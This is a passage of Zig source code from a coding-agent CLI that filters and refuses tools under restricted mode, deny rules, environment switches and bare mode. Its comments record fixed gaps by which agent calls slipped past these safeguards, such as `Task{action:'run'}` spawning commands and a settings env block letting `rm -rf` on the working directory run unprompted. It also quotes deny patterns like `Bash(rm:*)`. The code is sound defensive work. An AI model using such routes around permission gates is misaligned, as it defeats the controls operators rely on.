    // Documented (cli-reference): it is "a list of tools that should be
    // allowed without prompting the user for permission, in ADDITION to
    // settings.json files" -- a pre-approval, which
    // `permission_rules.Store.loadFromCliToolFlags` now layers in as real
    // allow rules. `--tools` is the flag that narrows the advertised surface,
    // and it is handled above. Treating `--allowedTools` as a restriction too
    // meant `--allowedTools "Bash(mkdir:*)"` deleted Read, Write, Grep and
    // everything else from the request while still not approving the mkdir.
    if (cfg.disallowed_tools.len > 0) {
        // bench-r2: a BARE `*` entry is a wildcard, not a tool name. The flag
        // is documented as "a bare tool name removes the matching tools from
        // Claude's context: `Edit` removes Edit, `*` removes every tool", and
        // `*` is never case-insensitively equal to `Bash`/`Read`/..., so
        // matching it as a literal name filtered nothing at all.
        //
        // Only the bare form is a wildcard: a SCOPED entry (`Bash(rm:*)`, or
        // even `*(rm:*)`) stays a permission rule about one call shape and
        // must leave the tool advertised, which is why this asks
        // `toolListHasBareName` rather than scanning the raw CSV for a `*`.
        if (permission_rules_mod.toolListHasBareName(cfg.disallowed_tools, "*")) return true;
        if (permission_rules_mod.toolListHasBareName(cfg.disallowed_tools, tool_name)) return true;
    }
    return false;
}

/// Env switch: "Set to 1 to turn off the WebFetch tool. The WebSearch tool
/// stays available." (env-vars reference). A FLEET-level switch -- an admin
/// pushes it through MDM or bakes it into a container image -- so it has to
/// remove the tool, not merely refuse each fetch.
pub const DISABLE_WEB_FETCH_ENV = "CLAUDE_CODE_DISABLE_WEB_FETCH";

/// Env switch: "Set to 1 to disable session-scoped scheduled tasks. The
/// `/loop` skill and `CronCreate` become unavailable and any already-scheduled
/// tasks stop firing, including tasks that are already running mid-session"
/// (env-vars reference).
///
/// A FLEET-level switch like `DISABLE_WEB_FETCH_ENV`, and for a sharper
/// reason: the case it covers is a container or CI image that must not let a
/// session arm a timer at all. So it REMOVES the tool rather than refusing
/// each call, and it is not overridable by `--tools` -- the documented
/// `--tools` escape hatch belongs to `--restricted` alone
/// (`ToolRemoval.namedInToolsFlag`).
///
/// The sentence has three halves and each has its own reader: the tool goes
/// through `ToolRemoval` here, the `/loop` skill through
/// `core/bundled_skills.zig`'s per-skill `enabled` gate, and the already
/// scheduled tasks through `core/cron.zig`'s poll. The name itself lives in
/// that leaf module, so the three readers cannot drift apart.
pub const DISABLE_CRON_ENV = @import("core/cron.zig").DISABLE_CRON_ENV;

/// Is `tool_name` the `CronCreate` tool, under either name dispatch answers
/// to (`tool_dispatch.zig`'s `{ "CronCreate", "cron_create" }` entry)?
///
/// `CronDelete`/`CronList` are deliberately NOT here. The documented sentence
/// names `CronCreate` and the `/loop` skill, and nothing else; cancelling and
/// listing what a previous session left behind takes no timer and is the only
/// way an operator who flips the switch mid-flight can clean up.
fn isCronCreateToolName(tool_name: []const u8) bool {
    return std.ascii.eqlIgnoreCase(tool_name, "CronCreate") or
        std.ascii.eqlIgnoreCase(tool_name, "cron_create");
}

/// The four documented env switches over the critical-path removal check
/// (permission-modes, "Critical paths"). All four are read from the LAUNCH
/// environment only -- "Claude Code ignores the variable in a settings file's
/// `env` block", and the settings reference lists each of them as "ignored
/// from every file", user settings included.
///
/// `env_mod.getenv` is NOT what gives that on its own: it reads
/// `core/env.zig`'s in-process override map first, and `main.applySettingsEnvToProcess`
/// installs every settings `env` pair into that map. So the names are
/// withheld there, by `main.appliesLateSafely` -- which is the one place that
/// decides what a settings file may and may not install in this process, and
/// which keeps their documented SUBPROCESS effect through `cfg.settings_env`.
/// Until that arm existed, a `user settings` `env` block switched the floor
/// off and `rm -rf <working directory>` ran unprompted in
/// `bypassPermissions`; adding a fifth variable here means adding it there.
///
/// The first turns the whole floor off, and only in `bypassPermissions` mode;
/// the other three turn off one ROW of the table each, so they are passed
/// into `critical_paths.Context` rather than checked here.
pub const EVEN_MORE_DANGEROUS_ENV = "CLAUDE_CODE_EVEN_MORE_DANGEROUSLY_SKIP_PERMISSIONS";
pub const DISABLE_SUBSTITUTION_RM_ENV = "CLAUDE_CODE_DISABLE_SUBSTITUTION_RM_PROMPT";
pub const DISABLE_INLINE_SHELL_RM_ENV = "CLAUDE_CODE_DISABLE_INLINE_SHELL_RM_PROMPT";
pub const DISABLE_MOUNTED_DRIVE_RM_ENV = "CLAUDE_CODE_DISABLE_MOUNTED_DRIVE_RM_PROMPT";

/// Is `tool_name` the `Skill` tool? Case-insensitive, which covers both
/// spellings `isRuntimeInterceptedTool` lists for it.
///
/// `--bare`'s removal arm. Bare mode is documented as "skipping
/// auto-discovery of your hooks, skills, custom commands, subagents,
/// installed plugins, MCP servers, auto memory, and CLAUDE.md", and -- under
/// what bare mode limits -- that Claude "doesn't get the list of available
/// skills, including skills from an `--add-dir` folder" (headless, "Start
/// faster with bare mode").
///
/// `core/prompt_engine.zig` already suppresses the LISTING, which is the
/// second sentence. That left the request advertising a `Skill` tool whose
/// every argument the model had no way to learn -- `Skill` is in
/// `tool_schemas.zig`'s `ALWAYS_LOADED_TOOL_NAMES`, so nothing else dropped
/// it -- so the schema and its description were still billed on every turn of
/// the run whose whole purpose is to stop paying for them. The listing being
/// empty is exactly why the tool has nothing left to name.
///
/// Note which neighbours are NOT here. `--agents`, `--mcp-config` and
/// `--plugin-dir`/`--plugin-url` are documented as the way to load those
/// things *in* bare mode, so `Agent`, `ListAgents` and the MCP tools stay:
/// bare mode skips DISCOVERY, and a flag-loaded extension is not discovery.
/// Only the skills listing is documented as absent outright.
fn isSkillToolName(tool_name: []const u8) bool {
    return std.ascii.eqlIgnoreCase(tool_name, "Skill");
}

/// Is `tool_name` the WebFetch tool, under either name dispatch answers to
/// (`tool_dispatch.zig`'s `{ "WebFetch", "web_fetch" }` entry)?
fn isWebFetchToolName(tool_name: []const u8) bool {
    return std.ascii.eqlIgnoreCase(tool_name, "WebFetch") or
        std.ascii.eqlIgnoreCase(tool_name, "web_fetch");
}

/// `--restricted` ("Restricted mode for evaluation harnesses: removes
/// WebFetch and built-in tools that run commands or code", cli-reference):
/// the built-in tools whose OWN JOB is to execute a command or a block of
/// code the model supplied, plus WebFetch, which the flag names outright.
///
/// Every dispatch alias each tool answers to is listed (see
/// `tool_dispatch.zig`'s handler table), because this same predicate closes
/// the dispatch gate as well as the advertised set -- a harness that removed
/// `Bash` but still ran `shell` would not be restricted at all. Aliases that
/// differ from a listed name only by case are already covered by the
/// case-insensitive compare and are left out.
///
/// A NAME is not the whole story, though: `Task{action:"run"}` reaches the
/// same handler as `TaskRun` without naming it, so the dispatch gate asks
/// `isRestrictedModeRemovedCall` -- this list OR that action -- and only the
/// advertised-set filter, which has no arguments to judge, goes by name
/// alone. Any future tool that multiplexes an executing action belongs in
/// `isTaskRunAction`'s shape, not here.
///
/// Deliberately NOT here: the tools that shell out to a FIXED command of
/// zcode's own choosing rather than one the model wrote (`GitCommit`,
/// `git_apply`, `GitDiff`, `GitLog`, `OpenPR`, `EnterWorktree`), the file
/// tools, and `Agent` -- a subagent inherits this same `Config`, so its own
/// dispatch gate refuses the shell for exactly the same reason.
const RESTRICTED_REMOVED_TOOL_NAMES = [_][]const u8{
    // Named outright by the flag's documentation.
    "WebFetch",
    "web_fetch",
    // The shell itself.
    "Bash",
    "shell",
    // Runs a shell command in the background.
    "Monitor",
    // "Execute a batch of primitive tool calls (Read/Write/Edit/Glob/Grep/
    // Bash) in one round-trip" -- a shell by another name.
    "REPL",
    // Runs the project's test command.
    "RunTests",
    "run_tests",
    // Runs a task's `command` as a background process.
    "TaskRun",
    "task_run",
};

/// Does `--restricted` remove `tool_name`? Name-only; the `--tools` escape
/// hatch is applied by the caller (`ToolRemoval.removes`).
pub fn isRestrictedModeRemovedToolName(tool_name: []const u8) bool {
    for (RESTRICTED_REMOVED_TOOL_NAMES) |name| {
        if (std.ascii.eqlIgnoreCase(name, tool_name)) return true;
    }
    return false;
}

/// `Task{action:"run"}` -- the one ACTION-shaped route to the same code
/// `TaskRun` runs. zcode's `Task` tool is a CRUD multiplexer
/// (`action=create|get|update|list|stop|output|run|poll|claim`) and
/// `tool_dispatch.handleTask` sends `action:"run"` straight to the `TaskRun`
/// handler, which writes a script and spawns it detached
/// (`tools/task.zig`'s `writeTaskScript` + `spawnDetachedScript`).
///
/// A name-shaped removal list cannot see that. `TaskRun` is on
/// `RESTRICTED_REMOVED_TOOL_NAMES`; `Task`, which answers the same request,
/// was not -- so `Task{"action":"run","command":"..."}` sailed past the
/// dispatch gate with `effective_name == "Task"`, spawned the command and
/// reported the pid. (`canonicalToolNameForArgs` rewrites `Task` to `Agent`
/// only for Agent-shaped arguments, so a CRUD-shaped call keeps the name.)
/// Neither name is in `ALWAYS_LOADED_TOOL_NAMES`, so neither is advertised by
/// default -- but both are unconditionally DISPATCHABLE
/// (`tool_dispatch.zig`'s handler table), reachable through `ToolSearch`, and
/// replayable from resumed history, which is the whole reason this gate
/// exists rather than the schema filter alone.
///
/// Gating the ACTION rather than the tool is what keeps the flag honest in
/// both directions: `Task` stays advertised so the model can still track
/// work, and the one action that executes something does not run.
fn isTaskRunAction(tool_name: []const u8, args: []const u8) bool {
    if (!std.ascii.eqlIgnoreCase(tool_name, "Task") and
        !std.ascii.eqlIgnoreCase(tool_name, "task")) return false;
    const action = tool_registry.getArg(args, "action") orelse return false;
    return std.ascii.eqlIgnoreCase(std.mem.trim(u8, action, " \t\r\n"), "run");
}

/// Does `--restricted` refuse this CALL -- name or executing action? The
/// args-aware companion to `isRestrictedModeRemovedToolName`, for the
/// dispatch gate (a schema has no arguments to judge, so the advertised-set
/// filter stays on the name alone).
pub fn isRestrictedModeRemovedCall(tool_name: []const u8, args: []const u8) bool {
    return isRestrictedModeRemovedToolName(tool_name) or isTaskRunAction(tool_name, args);
}

/// Does a BARE `deny` rule in `rules` remove `tool_name` from the advertised
/// set? ("A tool matched by a bare-name glob deny rule is removed from
/// Claude's context", permissions reference.)
///
/// Only the bare form removes. A SCOPED entry -- `WebFetch(domain:*)`,
/// `Bash(rm:*)`, even `*(rm:*)` -- stays a rule about one CALL SHAPE and must
/// leave the tool advertised so the model can still make the calls the rule
/// does not cover; that half is pinned by the
/// `webfetch-domain-deny-keeps-tool` parity scenario and by
/// `isToolBlockedByCliFlags`'s identical `toolListHasBareName` reasoning for
/// `--disallowedTools`.
///
/// WHICH tools a bare deny rule covers is decided by
/// `permission_rules.toolMatches(.deny, …)` -- the same function the CALL gate
/// uses -- and not by a second matcher here. So the tool position is a glob
/// (`mcp__*` removes every MCP tool across every server, including servers the
/// admin who wrote the rule has never heard of; `*` removes everything), AND
/// the documented MCP server-level form is honoured (permissions, MCP, on a
/// server whose name contains `__`: "As a deny or ask rule, though, each of
/// those two names also covers every tool of the `reports__v2` server").
///
/// This seam used to apply `globMatchCase` alone, which is not the whole deny
/// grammar: `deny: ["mcp__reports"]` refused every call to the `reports__v2`
/// server's tools while leaving every one of them advertised in the request --
/// the exact removal/refusal asymmetry that `deny: ["mcp__*"]` had in the
/// opposite direction one round earlier. One matcher, so it cannot happen a
/// third time.
pub fn denyRulesRemoveTool(
    rules: *const permission_rules_mod.Store,
    cwd: []const u8,
    tool_name: []const u8,
) bool {
    for (rules.rules.items) |*rule| {
        if (rule.action != .deny) continue;
        if (rule.args_contains.len > 0) continue;
        switch (rule.scope) {
            .global => {},
            .workspace => |root| if (!permission_rules_mod.pathWithin(cwd, root)) continue,
        }
        // The call gate's own matcher, with the rule's own action: a bare deny
        // rule removes exactly the tools it refuses. Case-insensitive inside,
        // matching `toolListHasBareName`, the sibling bare-name test the flag
        // path uses, so one spelling of a tool name does not mean two
        // different things in two rule sources.
        if (permission_rules_mod.toolMatches(.deny, rule.tool, tool_name)) return true;
        // The Bash family: "Deny rule: if the rule is in place when the
        // session starts, Claude doesn't have the Monitor tool, so it can't
        // start the watch" (tools-reference, "Bash rules that deny or prompt
        // for WebSocket watches"). `toolMatches` is tool-name equality and
        // cannot know that, so the one predicate the CALL gate reads
        // (`permission_rules.isMonitorTool`, via `bashFamilyCovers`) answers
        // here as well -- otherwise `deny: ["Bash"]` removed Bash and left
        // Monitor advertised as a second, unpoliced way to run a command.
        if (permission_rules_mod.bashFamilyCovers(rule.tool, tool_name)) return true;
    }
    return false;
}

/// The documented switches that REMOVE a tool from the request's tool set,
/// rather than letting the call through to be refused at dispatch:
///
///   1. a BARE `permissions.deny` entry (tool position may be a glob) --
///      which, for a `Bash` deny, takes `Monitor` with it
///      (`permission_rules.bashFamilyCovers`),
///   2. `CLAUDE_CODE_DISABLE_WEB_FETCH`,
///   3. `CLAUDE_CODE_DISABLE_CRON` (`CronCreate`),
///   4. `--restricted`,
///   5. `--bare` (bare mode discovers no skills, so `Skill` goes with them),
///   6. `--disallowedTools` (already handled by `isToolBlockedByCliFlags`;
///      its rules land in the same store, so (1) covers it a second time).
///
/// Resolved once per turn so the env read and the "is there anything to do at
/// all" scan do not repeat per schema. `rules`/`cwd` are optional: a caller
/// with no rule store in hand (a unit test, a surface that has not loaded
/// settings) still gets (2), (3) and (4).
pub const ToolRemoval = struct {
    cfg: *const @import("core/config.zig").Config,
    rules: ?*const permission_rules_mod.Store = null,
    cwd: []const u8 = "",
    /// `CLAUDE_CODE_DISABLE_WEB_FETCH` truthy, read once.
    disable_web_fetch: bool = false,
    /// `CLAUDE_CODE_DISABLE_CRON` truthy, read once.
    disable_cron: bool = false,
    /// Is there at least one bare `deny` rule in `rules`? Scanned once so
    /// `any()` is O(rules) per turn rather than O(rules x schemas).
    has_bare_deny_rule: bool = false,

    pub fn resolve(
        cfg: *const @import("core/config.zig").Config,
        rules: ?*const permission_rules_mod.Store,
        cwd: []const u8,
    ) ToolRemoval {
        var bare_deny = false;
        if (rules) |store| {
            for (store.rules.items) |*rule| {
                if (rule.action == .deny and rule.args_contains.len == 0) {
                    bare_deny = true;
                    break;
                }
            }
        }
        return .{
            .cfg = cfg,
            .rules = rules,
            .cwd = cwd,
            .disable_web_fetch = env_mod.isEnvTruthy(DISABLE_WEB_FETCH_ENV),
            .disable_cron = env_mod.isEnvTruthy(DISABLE_CRON_ENV),
            .has_bare_deny_rule = bare_deny,
        };
    }

    /// Can this removal pass drop anything at all? Lets a caller skip the
    /// filter (and its allocation) entirely in the common case.
    pub fn any(self: ToolRemoval) bool {
        return self.disable_web_fetch or self.disable_cron or self.cfg.restricted or
            self.cfg.bare or self.has_bare_deny_rule;
    }

    /// Is `tool_name` removed from the ADVERTISED set? Name-only, because a
    /// schema carries no arguments to judge.
    pub fn removes(self: ToolRemoval, tool_name: []const u8) bool {
        // `--bare` is the one arm that lives HERE rather than in
        // `removesName`, so it reaches the advertised set and the two
        // name-only seams `ToolVisibility` derives from this predicate, and
        // NOT the dispatch gate. Bare mode is about what a request carries,
        // not about authority: it is set by whoever launched the CLI, it
        // removes no permission, and a `Skill` call that does arrive (from
        // resumed history, or from a plugin the operator loaded by flag --
        // the documented way to bring skills INTO a bare run) is already
        // answered correctly one layer up, by the runtime's own skill
        // interception finding no such skill. Refusing it at the gate would
        // only replace that answer with a message naming flags the operator
        // never passed.
        if (self.cfg.bare and isSkillToolName(tool_name)) return true;
        return self.removesName(tool_name, false, "");
    }

    /// Is this CALL refused? `removes` plus the executing ACTIONS of tools
    /// the name list leaves alone -- `Task{action:"run"}`, whose handler is
    /// the one `TaskRun` runs. The dispatch gate asks this one; the
    /// advertised-set filter asks `removes`.
    pub fn removesCall(self: ToolRemoval, tool_name: []const u8, args: []const u8) bool {
        return self.removesName(tool_name, true, args);
    }

    fn removesName(
        self: ToolRemoval,
        tool_name: []const u8,
        judge_args: bool,
        args: []const u8,
    ) bool {
        if (self.disable_web_fetch and isWebFetchToolName(tool_name)) return true;
        if (self.disable_cron and isCronCreateToolName(tool_name)) return true;
        if (self.cfg.restricted) {
            const restricted = if (judge_args)
                isRestrictedModeRemovedCall(tool_name, args)
            else
                isRestrictedModeRemovedToolName(tool_name);
            // The `--tools` escape hatch names a TOOL, so naming `Task` there
            // keeps the whole tool, run action included -- the same bargain
            // `--tools Bash` already strikes.
            if (restricted and !self.namedInToolsFlag(tool_name)) return true;
        }
        if (self.has_bare_deny_rule) {
            if (self.rules) |store| {
                if (denyRulesRemoveTool(store, self.cwd, tool_name)) return true;
            }
        }
        return false;
    }

    /// `--restricted`'s documented escape hatch: "To keep a removed tool,
    /// name it individually in `--tools`." Scoped to `--restricted` on
    /// purpose -- a `permissions.deny` entry,
    /// `CLAUDE_CODE_DISABLE_WEB_FETCH` and `CLAUDE_CODE_DISABLE_CRON` are not
    /// overridable this way, and every parity scenario that pins one of them
    /// passes a `--tools` list naming the tool it expects to be gone.
    fn namedInToolsFlag(self: ToolRemoval, tool_name: []const u8) bool {
        if (!self.cfg.tools_flag_set) return false;
        return toolNameListContains(self.cfg.tools_allowlist, tool_name);
    }
};

/// bench-r14: one layer's declared tool surface, as `resolveSearchTools` reads
/// it: a skill's `allowed-tools`/`disallowed-tools` frontmatter, borrowed from
/// whoever owns the strings. Two of these are in force at once -- the
/// `/name`-turn restriction and the session-long active one -- and they compose
/// the way `AgentRuntime.blockedBySkillRestriction` composes them: a tool has
/// to clear every surface to be callable.
pub const SkillToolSurface = struct {
    allowed_tools: []const []const u8 = &.{},
    disallowed_tools: []const []const u8 = &.{},

    /// Would a call to `tool_name` be refused at dispatch by this surface?
    /// The dispatch gate's own predicate, so the two cannot disagree.
    pub fn blocks(self: SkillToolSurface, tool_name: []const u8) bool {
        return skills_types.isToolBlockedBySkillRestriction(
            self.allowed_tools,
            self.disallowed_tools,
            tool_name,
        );
    }
};

/// Would a call to `tool_name` be refused by ANY of `surfaces`?
fn skillSurfacesBlock(surfaces: []const SkillToolSurface, tool_name: []const u8) bool {
    for (surfaces) |surface| {
        if (surface.blocks(tool_name)) return true;
    }
    return false;
}

/// bench-r14: which of `Glob`/`Grep` this session has back.
///
/// Documented (tools-reference, "Glob tool behavior"): "On Windows, it's part
/// of the default tool set. On macOS, Linux, and WSL, Claude Code leaves Glob
/// and Grep out of the default tool set, and Claude searches with `find` and
/// `grep` through the Bash tool instead." On those platforms the tools come
/// back in these cases, and this is the function that asks:
///
///   1. `--tools` names the tool. "With `--tools` you get the ones you
///      list" -- so naming `Glob` there restores Glob and NOT Grep.
///   2. `--allowedTools` names either. "naming either tool in
///      `--allowedTools` restores both" -- the one place the two flags are
///      not interchangeable, and the reason this reads `Config` rather than
///      the permission engine: "An allow rule in a settings file doesn't
///      have this effect", so a `permissions.allow` entry of `Glob` must
///      restore nothing.
///   3. `Bash` is gone: "A permissions deny rule, the `--disallowedTools`
///      flag, or `--restricted` removes `Bash` from the session." With no
///      shell there is no `find` or `grep` either, so a session that denied
///      Bash and did not get these back could not look at the repository at
///      all. `read_only_tools` is zcode's own fourth route to the same
///      state -- plan, review and brainstorm rounds advertise no shell
///      because `Bash` is not on `read_only_tool_names` -- and it restores
///      them for exactly the reason the documented three do.
///   4. A subagent "lists `Glob` or `Grep` in its `tools` field and leaves
///      out `Bash`. The listed tools come back for that subagent only, or
///      for the whole session when it runs as the main session agent."
///      `active_agent` is that agent, and this is resolved per round, so a
///      nested loop and its parent each get their own answer.
///   5. The active skill's declared tool surface leaves `Bash` out. This is
///      arm (4) one layer down, and it is not optional: a skill's
///      `allowed-tools` frontmatter is a HARD dispatch gate
///      (`AgentRuntime.blockedBySkillRestriction` refuses the call outright),
///      so a skill that does not name `Bash` is a round with no shell by
///      exactly the mechanism arm (3) describes. The bundled `debug`
///      (`Read`, `Grep`, `Glob`) and `explain-usage` (`Read`, `Grep`) skills
///      are the live cases. Without this arm such a turn had no search route
///      at all: the shell refused at dispatch, and neither search tool in the
///      request.
///
///      Scoped the way arm (4) is scoped: "the LISTED tools come back", so a
///      skill restores the search tools it permits and no others.
///      `explain-usage` gets `Grep` and not `Glob`, and a skill whose list
///      names neither gets neither -- its author narrowed the surface to a
///      list with no search tool on it.
///
/// Not implemented: the Code Mode arm ("the code that Claude writes can call
/// both tools by default"), because zcode has no Code Mode to turn on.
///
/// The arms UNION rather than override: `--tools Bash,Glob` with
/// `--allowedTools Grep` restores both, each by its own rule. Deliberately
/// there is no arm that SUBTRACTS, including arm (5)'s own surface: a skill
/// restriction is enforced when the call is made and does not shrink the
/// advertised tool list (the behaviour
/// `bench/scenarios/skills-commands-agents/skill-disallowed-tools-refuses-the-call`
/// calibrated against the reference, and the reason `Bash` itself still ships
/// in a `/debug` request and is refused at dispatch). So `explain-usage` under
/// `--restricted` keeps the `Glob` that arm (3) restored, and that `Glob` call
/// is refused by the skill rather than by its absence.
pub fn resolveSearchTools(
    cfg: *const @import("core/config.zig").Config,
    rules: ?*const permission_rules_mod.Store,
    cwd: []const u8,
    active_agent: ?agents_mod.AgentSpec,
    read_only_tools: bool,
    skill_surfaces: []const SkillToolSurface,
) tool_registry.SearchToolSet {
    // On Windows they are in the default set and nothing has to restore them.
    if (!tool_registry.search_tools_out_of_default_set) return .both;

    // (3) first: it is the only arm that answers "both" for a reason that
    // has nothing to do with either tool being named.
    if (bashRemovedFromSession(cfg, rules, cwd, read_only_tools)) return .both;

    // (2) `--allowedTools`: either name restores both.
    if (toolNameListContains(cfg.allowed_tools, "Glob") or
        toolNameListContains(cfg.allowed_tools, "Grep")) return .both;

    var out = tool_registry.SearchToolSet{ .glob = false, .grep = false };

    // (1) `--tools`: exactly the ones listed. A not-passed flag, or the
    // literal `default`, restores nothing -- it is the base set, which is
    // the set this function exists to describe.
    if (cfg.tools_flag_set) {
        const trimmed = std.mem.trim(u8, cfg.tools_allowlist, " \t");
        if (trimmed.len > 0 and !std.ascii.eqlIgnoreCase(trimmed, "default")) {
            if (toolNameListContains(cfg.tools_allowlist, "Glob")) out.glob = true;
            if (toolNameListContains(cfg.tools_allowlist, "Grep")) out.grep = true;
        }
    }

    // (4) the active subagent's own `tools:` allowlist, which has to leave
    // `Bash` out for the restore to apply.
    if (active_agent) |agent| {
        // `restrictsTools`, the same predicate the advertised-set filter and
        // the dispatch gate ask: an agent that narrows its set with ONLY a
        // `disallowedTools: [Bash]` entry has dropped Bash just as surely as
        // one that left it off a `tools:` list, so the restore applies to it
        // too. The old `tools.len > 0 and !allowsAllTools` shape answered
        // "no narrowing" for that definition and left the child with neither
        // Bash nor the search tools.
        if (agents_mod.restrictsTools(&agent) and
            !agents_mod.allowsTool(&agent, "Bash"))
        {
            if (agents_mod.allowsTool(&agent, "Glob")) out.glob = true;
            if (agents_mod.allowsTool(&agent, "Grep")) out.grep = true;
        }
    }

    // (5) the active skill's own declared tool surface, which -- like an
    // agent's `tools:` list -- has to leave `Bash` out for the restore to
    // apply, and which restores only the search tools it would let the model
    // call. It does not take back one an earlier arm restored: see the
    // "no arm SUBTRACTS" paragraph above.
    if (skillSurfacesBlock(skill_surfaces, "Bash")) {
        if (!skillSurfacesBlock(skill_surfaces, "Glob")) out.glob = true;
        if (!skillSurfacesBlock(skill_surfaces, "Grep")) out.grep = true;
    }

    return out;
}

/// bench-r17: does this session have the task-tracking tools at all?
///
/// "The task-tracking tools, `TaskCreate`, `TaskGet`, `TaskUpdate`,
/// `TaskList`, and `TodoWrite`, are available by default only on Opus 4.7,
/// Sonnet 4.6, Haiku 4.5, and earlier models. ... On every other model, Claude
/// Code leaves the tools out unless you opt in. The same applies to a model ID
/// Claude Code doesn't recognize, such as a custom model name served through
/// an LLM gateway." (tools-reference, "Task tool availability".)
///
/// `model` is the id the round's request is really sent with
/// (`AgentRuntime.active_model`), never `cfg.default_model`: `/model`, an
/// `/agent` activation, an SDK `setActiveModel` and a skill or subagent
/// `model:` override all move the active model alone, and a tool set resolved
/// from the configured default would describe the run that was *configured*.
///
/// The three documented opt-ins, in the order the docs list them:
///
///   * `CLAUDE_CODE_ENABLE_TODO_TOOLS=1` -- "Claude Code then provides the
///     same tools on every model and every provider";
///   * `--allowedTools` naming one of the tools -- "Claude Code also opts the
///     session in";
///   * `--tools` listing them, which also restricts the session to what it
///     names, so the visibility filter does the narrowing and this only has to
///     say the session is opted in.
///
/// Any ONE of the five names is enough for all three arms: the opt-in is about
/// the family, and which arm of it the session gets is still
/// `CLAUDE_CODE_ENABLE_TASKS`'s decision.
///
/// Deliberately NOT an opt-in: a `permissions.allow` entry in a settings file.
/// `--allowedTools` is a flag and the docs name the flag; the same divergence
/// the search-tool restore documents ("An allow rule in a settings file
/// doesn't have this effect").
pub fn resolveTaskTrackingTools(
    cfg: *const @import("core/config.zig").Config,
    model: []const u8,
) bool {
    if (task_tool_models.forcedOnByEnv()) return true;
    if (anyTaskToolNamed(cfg.allowed_tools)) return true;
    if (cfg.tools_flag_set) {
        const trimmed = std.mem.trim(u8, cfg.tools_allowlist, " \t");
        if (trimmed.len > 0 and !std.ascii.eqlIgnoreCase(trimmed, "default") and
            anyTaskToolNamed(cfg.tools_allowlist)) return true;
    }
    return task_tool_models.availableByDefault(model);
}

/// Does this comma-separated tool-name list name any of the five
/// task-tracking tools?
fn anyTaskToolNamed(csv: []const u8) bool {
    if (csv.len == 0) return false;
    for (tool_registry.TASK_TRACKING_TOOL_NAMES) |name| {
        if (toolNameListContains(csv, name)) return true;
    }
    return toolNameListContains(csv, tool_registry.LEGACY_TASK_TRACKING_TOOL_NAME);
}

/// Is `Bash` out of this session's tool set by one of the routes that
/// restores the search tools? The three the docs name, plus zcode's own
/// read-only-round shell removal (see `resolveSearchTools`).
///
/// Deliberately NOT here: `--tools` narrowing that happens to omit `Bash`.
/// The documented list of Bash-removing switches is a deny rule,
/// `--disallowedTools` and `--restricted`; `--tools` has its own arm, whose
/// whole point is that you get the ones you list and nothing more.
fn bashRemovedFromSession(
    cfg: *const @import("core/config.zig").Config,
    rules: ?*const permission_rules_mod.Store,
    cwd: []const u8,
    read_only_tools: bool,
) bool {
    if (read_only_tools) return true;
    // `--restricted` removes the shell, unless `--tools` names it back (the
    // documented escape hatch `ToolRemoval.namedInToolsFlag` applies).
    if (cfg.restricted and
        !(cfg.tools_flag_set and toolNameListContains(cfg.tools_allowlist, "Bash"))) return true;
    // `--disallowedTools Bash`, or the bare `*` that removes every tool.
    if (cfg.disallowed_tools.len > 0 and
        (permission_rules_mod.toolListHasBareName(cfg.disallowed_tools, "*") or
            permission_rules_mod.toolListHasBareName(cfg.disallowed_tools, "Bash"))) return true;
    // A bare `permissions.deny` entry, tool position glob included -- the
    // same predicate the advertised-set removal pass asks.
    if (rules) |store| {
        if (denyRulesRemoveTool(store, cwd, "Bash")) return true;
    }
    return false;
}

/// The name-based half of the advertised-tool filter chain, as one predicate
/// over a single tool NAME.
///
/// Four of the passes that build a round's advertised schema list judge a
/// tool by its name alone: plan/review mode's read-only set
/// (`filterReadOnlySchemas`), an active agent's own `tools:` list
/// (`filterAgentSchemas`), `--tools`/`--allowedTools`/`--disallowedTools`
/// (`filterByCliToolFlags`), and the switches that REMOVE a tool -- a bare
/// `permissions.deny` entry, `--restricted`, `CLAUDE_CODE_DISABLE_WEB_FETCH`
/// (`filterByToolRemoval`). Every one of them is a filter over SCHEMAS, which
/// is no help to the two places that hold tool names and no schemas:
///
///   * the deferred half of the MCP tool set, which reaches the model as a
///     list of names in the MCP system reminder ("Deferred MCP tools: ..."),
///     and
///   * `ToolSearch`, which is handed a name and answers with a schema.
///
/// Both of those used to take the raw name list, so a tool the operator had
/// removed with `--disallowedTools`/`permissions.deny`/`--restricted`, or one
/// outside a subagent's `tools:` list, was still named to the model and still
/// had its full schema served on request -- disclosure plus wasted rounds,
/// since dispatch refuses the call. Deriving both sets from this one
/// predicate is what keeps them from disagreeing.
///
/// Each branch repeats the condition the chain guards its own pass with, so a
/// tool the chain keeps is never dropped here. The two passes left out are the
/// ones that are not name-only policy: the non-git-workspace filter and the
/// read-only-stall guard's escalation (`filterNonInspectionSchemas`), neither
/// of which can match an `mcp__*` name. The guard's FIRST round is not a pass
/// at all -- it refuses the call at dispatch and leaves the advertised block
/// alone; see `rewritesAdvertisedToolBlock`.
pub const ToolVisibility = struct {
    cfg: *const @import("core/config.zig").Config,
    read_only_tools: bool,
    active_agent: ?agents_mod.AgentSpec,
    has_cli_filters: bool,
    removal: ToolRemoval,

    pub fn resolve(
        cfg: *const @import("core/config.zig").Config,
        rules: ?*const permission_rules_mod.Store,
        cwd: []const u8,
        active_agent: ?agents_mod.AgentSpec,
        read_only_tools: bool,
    ) ToolVisibility {
        return .{
            .cfg = cfg,
            .read_only_tools = read_only_tools,
            .active_agent = active_agent,
            .has_cli_filters = hasCliToolFilters(cfg),
            .removal = ToolRemoval.resolve(cfg, rules, cwd),
        };
    }

    /// Would a schema named `tool_name` survive the filter chain?
    pub fn allows(self: ToolVisibility, tool_name: []const u8) bool {
        if (self.read_only_tools and !isReadOnlyTool(tool_name)) return false;
        if (self.active_agent) |agent| {
            // `restrictsTools`, not the old `tools.len > 0 and
            // !allowsAllTools` shape: this predicate is what filters the
            // DEFERRED half of the tool set (the names in the MCP system
            // reminder) and what `ToolSearch` asks before serving a schema,
            // so an agent that declares only `disallowedTools` -- or `tools:
            // ["*"]` plus a deny entry -- had a denied MCP tool advertised by
            // name and its schema served on request.
            if (agents_mod.restrictsTools(&agent) and
                !agents_mod.allowsTool(&agent, tool_name)) return false;
        }
        if (self.has_cli_filters and isToolBlockedByCliFlags(self.cfg, tool_name)) return false;
        if (self.removal.any() and self.removal.removes(tool_name)) return false;
        return true;
    }

    /// The same predicate as a value a tool handler can carry: `ToolSearch`
    /// lives in `tools/tool_dispatch.zig`, which cannot see this module (it is
    /// the layer below), so the decision travels as a callback on the tool
    /// request rather than as config the handler re-interprets.
    ///
    /// Borrows `self`, which must outlive the dispatch call.
    pub fn dispatchFilter(self: *const ToolVisibility) tool_registry.ToolVisibilityFilter {
        return .{ .ctx = @ptrCast(self), .allows_fn = allowsErased };
    }

